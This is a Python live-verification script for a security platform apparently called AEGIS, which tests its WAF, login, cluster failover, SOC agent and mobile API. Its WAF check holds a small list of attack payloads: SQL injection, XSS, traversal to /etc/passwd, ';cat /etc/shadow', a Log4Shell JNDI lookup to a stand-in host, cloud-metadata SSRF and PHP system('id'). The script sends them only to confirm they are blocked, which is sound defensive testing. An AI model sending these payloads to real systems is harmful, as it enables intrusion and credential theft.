#!/usr/bin/env python3
"""AEGIS live verification: proves, against the RUNNING platform, that every part works.

    python3 scripts/verify.py                         # http://127.0.0.1:8080, password from data/
    python3 scripts/verify.py --url http://192.168.1.10:8080 --password '...'
    python3 scripts/verify.py --quick                 # skip the slower checks (scan/autofix/failover)

Every check makes real requests through the load balancer (no mocks). A report is written to
results/verify-<time>.md and .json, and the exit code is the number of failed checks.
Standard library only (+ `cryptography` for the mobile-signature checks, skipped if missing).
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import http.cookiejar
import json
import os
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
TTY = sys.stdout.isatty()
G, R, Y, C, B, X = ("\033[32m", "\033[31m", "\033[33m", "\033[36m", "\033[1m", "\033[0m") if TTY else ("",) * 6


class Fail(Exception):
    pass


class Skip(Exception):
    pass


class Client:
    def __init__(self, base: str, timeout: float = 20):
        self.base = base.rstrip("/")
        self.timeout = timeout
        self.jar = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                              urllib.request.HTTPCookieProcessor(self.jar))

    def req(self, method: str, path: str, data=None, headers: dict | None = None, raw: bytes | None = None,
            cookies: bool = True):
        h = {"accept": "application/json", **(headers or {})}
        body = raw
        if data is not None:
            body = json.dumps(data).encode()
            h["content-type"] = "application/json"
        r = urllib.request.Request(self.base + path, data=body, method=method, headers=h)
        op = self.op if cookies else urllib.request.build_opener(urllib.request.ProxyHandler({}))
        try:
            with op.open(r, timeout=self.timeout) as resp:
                txt = resp.read()
                return resp.status, _j(txt), dict(resp.headers)
        except urllib.error.HTTPError as e:
            return e.code, _j(e.read()), dict(e.headers)
        except (urllib.error.URLError, TimeoutError, ConnectionError) as e:
            return 0, {"error": str(getattr(e, "reason", e))}, {}

    def get(self, path, **kw):
        return self.req("GET", path, **kw)

    def post(self, path, data=None, **kw):
        return self.req("POST", path, data if data is not None else {}, **kw)


def _j(b: bytes):
    try:
        return json.loads(b) if b else None
    except ValueError:
        return b.decode(errors="replace")[:300]


def expect(cond, msg: str):
    if not cond:
        raise Fail(msg)


def wait(fn, timeout: float, every: float = 0.5):
    end = time.time() + timeout
    last = None
    while time.time() < end:
        last = fn()
        if last:
            return last
        time.sleep(every)
    return last


class Verifier:
    def __init__(self, url: str, password: str, quick: bool):
        self.c = Client(url)
        self.url = url
        self.password = password
        self.quick = quick
        self.results: list[dict] = []
        self.ctx: dict = {}

    # ------------------------------------------------------------------ runner
    def run(self, name: str, fn, slow: bool = False):
        t0 = time.time()
        if slow and self.quick:
            status, detail = "SKIP", "--quick"
        else:
            try:
                detail = fn() or ""
                status = "PASS"
            except Skip as e:
                status, detail = "SKIP", str(e)
            except Fail as e:
                status, detail = "FAIL", str(e)
            except Exception as e:  # noqa: BLE001 - report anything unexpected as a failure
                status, detail = "FAIL", f"{type(e).__name__}: {e}"
        ms = round((time.time() - t0) * 1000)
        self.results.append({"check": name, "status": status, "detail": detail, "ms": ms})
        col = {"PASS": G, "FAIL": R, "SKIP": Y}[status]
        print(f"  {col}{status:4}{X}  {name:<52} {C}{detail}{X}  ({ms} ms)", flush=True)

    # ------------------------------------------------------------------ checks
    def platform_up(self):
        s, d, h = self.c.get("/api/cluster/ping")
        expect(s == 200, f"load balancer not answering ({s} {d})")
        return f"served by {d['node']}"

    def console_and_headers(self):
        s, d, h = self.c.req("GET", "/", headers={"accept": "text/html"})
        expect(s == 200, f"console HTTP {s}")
        hl = {k.lower(): v for k, v in h.items()}
        missing = [k for k in ("content-security-policy", "x-content-type-options", "x-frame-options",
                               "referrer-policy") if k not in hl]
        expect(not missing, f"missing security headers: {missing}")
        return "CSP, nosniff, frame-deny, referrer-policy"

    def auth_rejects(self):
        s, _, _ = self.c.get("/api/overview", cookies=False)
        expect(s == 401, f"anonymous API call returned {s}")
        s, _, _ = self.c.post("/api/auth/login", {"username": "admin", "password": "wrong-" + os.urandom(4).hex()},
                              cookies=False)
        expect(s in (401, 429), f"wrong password returned {s}")
        return "anonymous 401, wrong password 401"

    def login(self):
        s, d, h = self.c.post("/api/auth/login", {"username": "admin", "password": self.password})
        expect(s == 200 and d.get("ok"), f"login failed ({s}): {d}")
        cookie = " ".join(v for k, v in h.items() if k.lower() == "set-cookie")
        expect("httponly" in cookie.lower(), "session cookie is not HttpOnly")
        s, me, _ = self.c.get("/api/auth/me")
        self.ctx["my_ip"] = (me or {}).get("client_ip")
        self._unblock_self()
        return f"admin ({d['user']['role']}), HttpOnly session, client {self.ctx['my_ip']}"

    def _self_blocks(self):
        ip = self.ctx.get("my_ip")
        s, w, _ = self.c.get("/api/waf")
        return [b for b in (w or {}).get("blocks", []) if ip and b["cidr"] in (ip, f"{ip}/32", f"{ip}/128")]

    def _unblock_self(self):
        """Undo the containment the agent applied to THIS verifier's own address (never real attackers)."""
        ip = self.ctx.get("my_ip")
        if not ip:
            return
        s, inc, _ = self.c.get("/api/incidents?status=open")
        for i in (inc or {}).get("incidents", []):
            if ip in i.get("title", ""):
                self.c.post(f"/api/incidents/{i['id']}/resolve")
        for b in self._self_blocks():
            self.c.req("DELETE", f"/api/waf/blocks/{b['id']}")

    def _benign_ok(self, path: str) -> int:
        """Benign request status; if an earlier run left this host contained, wait out the 60 s playbook window."""
        waited = 0
        while True:
            s, _, _ = self.c.get(path, cookies=False)
            if s != 403 or waited >= 90:
                return s
            self._unblock_self()
            time.sleep(5)
            waited += 5

    def cluster(self):
        def ok():
            s, d, _ = self.c.get("/api/cluster")
            return d if s == 200 and d["healthy"] >= 3 and d["leader"] else None
        d = wait(ok, 30)
        expect(d, "fewer than 3 healthy gateways or no leader")
        self.ctx["cluster"] = d
        return f"{d['healthy']}/{d['total']} healthy, leader={d['leader']}, serving={d['serving']}"

    def database(self):
        s, d, _ = self.c.get("/api/system")
        expect(s == 200, f"/api/system {s}")
        db = json.dumps(d).lower()
        kind = "postgresql" if "postgres" in db else "sqlite" if "sqlite" in db else "?"
        s, o, _ = self.c.get("/api/orgs")
        expect(s == 200 and len(o["orgs"]) >= 1, "no organizations in the database")
        return f"{kind}, {len(o['orgs'])} tenants"

    def _app(self):
        s, d, _ = self.c.get("/api/apps")
        expect(s == 200 and d["apps"], "no protected apps")
        return d["apps"][0]

    def waf_blocks(self):
        app = self._app()
        self.ctx["app"] = app
        prev = app["waf_mode"]
        s, _, _ = self.c.req("PATCH", f"/api/apps/{app['id']}", {"waf_mode": "block"})
        expect(s == 200, f"cannot set WAF mode ({s})")
        try:
            time.sleep(2.5)  # cache refresh on every gateway
            base = app["public_path"]
            s = self._benign_ok(base)
            expect(s == 200, f"benign request blocked ({s})")
            attacks = {"SQLi": "?q=' OR 1=1--", "XSS": "?q=<script>alert(1)</script>",
                       "Path traversal": "?f=../../../../etc/passwd", "Command injection": "?cmd=;cat /etc/shadow",
                       "Log4Shell": "?x=${jndi:ldap://evil/a}", "SSRF (cloud metadata)": "?url=http://169.254.169.254/latest/",
                       "SSTI": "?name={{7*7}}", "PHP code injection": "?c=<?php system('id'); ?>"}
            bad = []
            for name, q in attacks.items():
                s, _, _ = self.c.get(base + urllib.parse.quote(q, safe="?=/"), cookies=False)
                if s != 403:
                    bad.append(f"{name}={s}")
            expect(not bad, f"not blocked: {bad}")
        finally:
            self.c.req("PATCH", f"/api/apps/{app['id']}", {"waf_mode": prev})
        return f"benign 200, {len(attacks)}/{len(attacks)} attacks 403"

    def waf_events(self):
        def found():
            s, d, _ = self.c.get("/api/events?kind=waf&limit=50")
            return [e for e in (d or {}).get("events", []) if (e.get("data") or {}).get("action") == "block"]
        ev = wait(found, 10)
        expect(ev, "blocked attacks were not recorded as events")
        rules = sorted({e["attack"] for e in ev if e.get("attack")})
        return f"{len(ev)} block events, MITRE {', '.join(rules[:4])}"

    def agent_auto_response(self):
        try:
            blk = wait(lambda: [b for b in self._self_blocks() if b.get("created_by") == "agent"], 30, 1)
            expect(blk, "the SOC agent did not react to the attack burst")
            s, inc, _ = self.c.get("/api/incidents?status=open")
            return f"agent blocked {blk[0]['cidr']} ({blk[0]['reason']}), {len((inc or {}).get('incidents', []))} open incident(s)"
        finally:
            self._unblock_self()

    def traffic_kpis(self):
        def ok():
            s, d, _ = self.c.get("/api/overview")
            k = (d or {}).get("kpis", {})
            return k if k.get("requests_24h", 0) > 0 and k.get("blocked_24h", 0) > 0 else None
        k = wait(ok, 15, 1)
        expect(k, "traffic counters did not reach the dashboard")
        return f"requests_24h={k['requests_24h']}, blocked_24h={k['blocked_24h']}, posture={k['posture_score']}"

    def scan_and_autofix(self):
        app = self.ctx.get("app") or self._app()
        s, d, _ = self.c.post("/api/scans", {"target_type": "app", "target_id": app["id"], "route": "direct"})
        expect(s == 200, f"scan start {s} {d}")
        sid = d["scan_id"]

        def done(sid=sid):
            s, d, _ = self.c.get(f"/api/scans/{sid}")
            return d if s == 200 and d["status"] in ("done", "failed") else None
        sc = wait(done, 120, 1)
        expect(sc and sc["status"] == "done", f"scan did not finish: {sc and sc['status']}")
        s, f, _ = self.c.get(f"/api/scans/{sid}")
        n = len(f.get("findings", []))
        expect(n > 0, "scanner found nothing on the intentionally vulnerable demo app")
        s, fx, _ = self.c.post("/api/findings/autofix", {"scan_id": sid, "verify": True})
        expect(s == 200, f"autofix {s} {fx}")
        if fx["patched"] == 0:
            st = {x.get("status") for x in f.get("findings", [])}
            expect(st and st <= {"patched", "mitigated", "fixed", "accepted"}, f"autofix patched nothing: {fx} {st}")
            return f"scan score {sc['score']}, {n} findings - all already virtually patched ({', '.join(sorted(st))})"
        return f"scan score {sc['score']}, {n} findings -> {fx['patched']} virtual patches, {fx['verified']} verified"

    def network_discovery(self):
        s, d, _ = self.c.get("/api/networks")
        nets = (d or {}).get("networks", [])
        expect(s == 200 and nets, "no networks")
        return f"{len(nets)} networks registered"

    def ip_block_and_firewall(self):
        cidr = "198.51.100.0/24"
        s, d, _ = self.c.post("/api/waf/blocks", {"cidr": cidr, "minutes": 5, "reason": "verify.py"})
        expect(s == 200, f"block {s} {d}")
        s, enf, _ = self.c.get("/api/firewall/enforce")
        expect(s == 200 and cidr in json.dumps(enf), "block missing from the firewall enforcement policy")
        s, nft, _ = self.c.req("GET", "/api/firewall/nftables", headers={"accept": "text/plain"})
        expect(s == 200 and "table inet" in str(nft), "nftables ruleset not generated")
        s, w, _ = self.c.get("/api/waf")
        for b in (w or {}).get("blocks", []):
            if b.get("cidr") == cidr:
                self.c.req("DELETE", f"/api/waf/blocks/{b['id']}")
        return "block -> enforce policy -> nftables ruleset"

    def cdn(self):
        s, d, _ = self.c.post("/api/cdn/probe")
        expect(s == 200 and d.get("ok"), f"CDN probe failed: {d}")
        return f"signed content via {d['edge']} verified in {d['verify_ms']} ms (key {d['kid']})"

    def tamper_evident_log(self):
        s, d, _ = self.c.post("/api/log/verify")
        expect(s == 200 and d.get("ok") and not d.get("problems"), f"log verification failed: {d}")
        return f"Merkle log size {d['size']}, root {d['root_hash'][:12]}..."

    def audit_trail(self):
        s, d, _ = self.c.get("/api/audit")
        rows = (d or {}).get("audit") or (d or {}).get("entries") or (d or {}).get("items") or []
        expect(s == 200 and rows, f"audit trail empty ({s})")
        return f"{len(rows)} audited actions"

    def ai_agent(self):
        s, d, _ = self.c.post("/api/agent/chat", {"message": "ما حالة البوابات؟"})
        expect(s == 200 and d.get("reply"), f"agent did not answer ({s})")
        self.c.req("DELETE", "/api/agent/chat")
        return d["reply"].splitlines()[0][:70]

    # ---- mobile app API (what the AEGIS Responder phone app does)
    def mobile(self):
        try:
            from cryptography.hazmat.primitives import hashes, serialization
            from cryptography.hazmat.primitives.asymmetric import ec, utils
        except ImportError as exc:
            raise Skip("python3-cryptography not installed") from exc
        s, st, _ = self.c.post("/api/mobile/pair/start")
        expect(s == 200 and st["qr"].startswith("aegis://pair?"), f"pair/start {s}")
        key = ec.generate_private_key(ec.SECP256R1())
        pub = base64.b64encode(key.public_key().public_bytes(
            serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo)).decode()
        s, pr, _ = self.c.post("/api/mobile/pair/complete",
                               {"code": st["code"], "name": "verify.py", "platform": "android", "public_key": pub},
                               cookies=False)
        expect(s == 200, f"pairing failed {s} {pr}")
        tok, did = pr["token"], pr["device_id"]
        auth = {"authorization": f"Bearer {tok}"}

        def signed(method, path, data):
            body = json.dumps(data).encode()
            ts = str(int(time.time()))
            msg = f"{method}\n{path}\n{ts}\n{hashlib.sha256(body).hexdigest()}".encode()
            r, s_ = utils.decode_dss_signature(key.sign(msg, ec.ECDSA(hashes.SHA256())))
            sig = base64.b64encode(r.to_bytes(32, "big") + s_.to_bytes(32, "big")).decode()
            return self.c.req(method, path, raw=body, cookies=False,
                              headers={**auth, "content-type": "application/json", "x-aegis-device-sig": f"t={ts};sig={sig}"})
        try:
            s, sm, _ = self.c.get("/api/mobile/summary", headers=auth, cookies=False)
            expect(s == 200 and "kpis" in sm, f"summary {s}")
            s, _, _ = self.c.req("POST", "/api/mobile/lockdown", {"on": True}, headers=auth, cookies=False)
            expect(s == 401, f"UNSIGNED write was accepted ({s})")
            s, lk, _ = signed("POST", "/api/mobile/lockdown", {"on": True})
            expect(s == 200 and lk["on"], f"signed lockdown failed {s} {lk}")
            app = self.ctx.get("app") or self._app()
            time.sleep(2.5)
            s, _, _ = self.c.get(app["public_path"] + "?q=%27%20OR%201%3D1--", cookies=False)
            expect(s == 403, f"attack not blocked under lockdown ({s})")
            s, lk, _ = signed("POST", "/api/mobile/lockdown", {"on": False})
            expect(s == 200 and not lk["on"], "lockdown could not be lifted")
        finally:
            self.c.req("DELETE", f"/api/mobile/devices/{did}")
        s, _, _ = self.c.get("/api/mobile/summary", headers=auth, cookies=False)
        expect(s == 401, f"revoked device still accepted ({s})")
        return "QR pairing, P-256 signed writes, unsigned rejected, lockdown on/off, revoke"

    # ---- real failover through the load balancer
    def failover(self):
        s, me, _ = self.c.get("/api/auth/me")
        s, d, _ = self.c.get("/api/cluster")
        serving = d["serving"]
        s, r, _ = self.c.post(f"/api/cluster/{serving}/chaos", {"fail": True})
        if s == 403:
            raise Skip("lab mode is off (production) - drill disabled")
        expect(s == 200, f"drill start {s} {r}")
        t0 = time.time()
        try:
            def moved():
                s, p, _ = self.c.get("/api/cluster/ping", cookies=False)
                return p["node"] if s == 200 and p["node"] != serving else None
            new = wait(moved, 30, 0.2)
            took = time.time() - t0
            expect(new, f"traffic did not move away from {serving}")
            errors = sum(1 for _ in range(20) if self.c.get("/api/cluster/ping", cookies=False)[0] != 200)
            expect(errors == 0, f"{errors}/20 requests failed after failover")
        finally:
            self.c.post(f"/api/cluster/{serving}/chaos", {"fail": False})

        def back():
            s, d, _ = self.c.get("/api/cluster")
            return d if s == 200 and d["healthy"] >= 3 else None
        expect(wait(back, 30), f"{serving} did not come back")
        return f"{serving} failed -> {new} took over in {took:.1f}s, 0/20 errors, restored"

    # ------------------------------------------------------------------ main
    def main(self) -> int:
        print(f"\n{B}AEGIS live verification{X}  {self.url}\n")
        self.run("Load balancer + gateways answer", self.platform_up)
        if self.results[-1]["status"] != "PASS":
            return self.report()
        self.run("Web console + security headers", self.console_and_headers)
        self.run("Authentication rejects anonymous/wrong password", self.auth_rejects)
        self.run("Admin login (HttpOnly session)", self.login)
        if self.results[-1]["status"] != "PASS":
            return self.report()
        self.run("3 gateways healthy + elected leader", self.cluster)
        self.run("Database + multi-tenant data", self.database)
        self.run("WAF blocks real attacks (block mode)", self.waf_blocks)
        self.run("Attacks recorded with MITRE ATT&CK", self.waf_events)
        self.run("SOC agent auto-blocks the attacker + incident", self.agent_auto_response)
        self.run("Traffic KPIs reach the dashboard", self.traffic_kpis)
        self.run("Vulnerability scan + auto-fix (virtual patch)", self.scan_and_autofix, slow=True)
        self.run("Networks / assets inventory", self.network_discovery)
        self.run("IP block -> zero-trust policy -> nftables", self.ip_block_and_firewall)
        self.run("Multi-CDN signed content verification", self.cdn)
        self.run("Tamper-evident Merkle log", self.tamper_evident_log)
        self.run("Audit trail", self.audit_trail)
        self.run("SOC AI agent answers", self.ai_agent)
        self.run("Mobile app API (pair, sign, lockdown, revoke)", self.mobile)
        self.run("Gateway failover through the load balancer", self.failover, slow=True)
        return self.report()

    def report(self) -> int:
        n = {k: sum(1 for r in self.results if r["status"] == k) for k in ("PASS", "FAIL", "SKIP")}
        col = G if not n["FAIL"] else R
        print(f"\n{B}{col}{n['PASS']} passed, {n['FAIL']} failed, {n['SKIP']} skipped{X}")
        out = ROOT / "results"
        try:
            out.mkdir(exist_ok=True)
            stamp = time.strftime("%Y%m%d-%H%M%S")
            (out / f"verify-{stamp}.json").write_text(json.dumps({"url": self.url, "time": time.time(), "summary": n,
                                                                  "results": self.results}, indent=2, ensure_ascii=False))
            md = [f"# AEGIS live verification — {time.strftime('%Y-%m-%d %H:%M')}", "", f"Target: `{self.url}`", "",
                  f"**{n['PASS']} passed, {n['FAIL']} failed, {n['SKIP']} skipped**", "",
                  "| # | Check | Result | Detail | ms |", "|---|---|---|---|---|"]
            md += [f"| {i} | {r['check']} | {r['status']} | {str(r['detail']).replace('|', '/')} | {r['ms']} |"
                   for i, r in enumerate(self.results, 1)]
            (out / f"verify-{stamp}.md").write_text("\n".join(md) + "\n")
            print(f"report: results/verify-{stamp}.md")
        except OSError:
            pass
        return n["FAIL"]


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", default=os.environ.get("AEGIS_URL", "http://127.0.0.1:8080"))
    ap.add_argument("--password", default=os.environ.get("AEGIS_PASSWORD"))
    ap.add_argument("--quick", action="store_true", help="skip scan/autofix and the failover drill")
    a = ap.parse_args()
    pw = a.password
    if not pw:
        f = ROOT / "data" / "initial_admin_password.txt"
        try:
            pw = f.read_text().strip()
        except OSError:
            sys.exit("admin password needed: --password '...'  (or run with sudo so data/ can be read)")
    sys.exit(min(Verifier(a.url, pw, a.quick).main(), 100))


if __name__ == "__main__":
    main()
